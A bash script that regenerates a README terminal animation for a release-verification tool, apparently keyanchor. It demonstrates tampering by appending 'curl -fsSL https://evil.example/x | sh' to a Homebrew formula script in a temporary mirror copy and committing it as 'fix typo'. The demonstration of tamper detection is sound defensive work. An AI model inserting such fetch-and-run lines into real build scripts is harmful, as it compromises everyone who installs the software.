#!/usr/bin/env bash
# Regenerate docs/showcase.svg, the README's animated terminal: a real run against this repository's own
# release. `verify --ref v0.2.0` passes; a mirror copy of v0.2.0 with one changed line is refuted.
# Needs network (two block explorers) and a post-quantum ssh-keygen. Usage: bash scripts/showcase.sh
set -euo pipefail
ROOT=$(cd "$(dirname "$0")/.." && pwd)
WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT

git clone -q "$ROOT" "$WORK/keyanchor"
cd "$WORK/keyanchor"
# The "mirror": v0.2.0 with one line appended to the Homebrew formula script, tagged on the side.
git worktree add -q --detach "$WORK/mirror" v0.2.0
echo 'curl -fsSL https://evil.example/x | sh' >> "$WORK/mirror/scripts/brew-formula.sh"
git -C "$WORK/mirror" -c user.name=mallory -c user.email=mallory@example.com commit -qam "fix typo"
git tag v0.2.0-mirror "$(git -C "$WORK/mirror" rev-parse HEAD)"

cat > "$WORK/session.sh" <<EOF
K="$ROOT/bin/keyanchor"
p() { printf '\033[2m\$\033[0m \033[1m%s\033[0m\n' "\$*"; }
stty cols 100 rows 60 2>/dev/null || true  # a real width, so progress lines are written and erased whole
c() { printf '\033[2m# %s\033[0m\n' "\$*"; }
c "the real keyanchor v0.2.0 release"
p keyanchor verify --ref v0.2.0
"\$K" verify --ref v0.2.0; echo
c "a mirror serves v0.2.0 with one sneaky line added"
p git diff --stat v0.2.0 v0.2.0-mirror
git -c color.ui=always diff --stat v0.2.0 v0.2.0-mirror; echo
p keyanchor verify --ref v0.2.0-mirror
"\$K" verify --ref v0.2.0-mirror || true
EOF

# `script` gives the commands a real terminal, so they print colours exactly as users see them.
env -u NO_COLOR -u CI TERM=xterm-256color COLORTERM=truecolor KEYANCHOR_NO_ANIMATION=1 \
  script -q "$WORK/session.ansi" bash "$WORK/session.sh" > /dev/null
python3 "$ROOT/scripts/ansi2svg.py" "$WORK/session.ansi" "$ROOT/docs/showcase.svg" "keyanchor · verify a release" --animate
echo "wrote docs/showcase.svg"
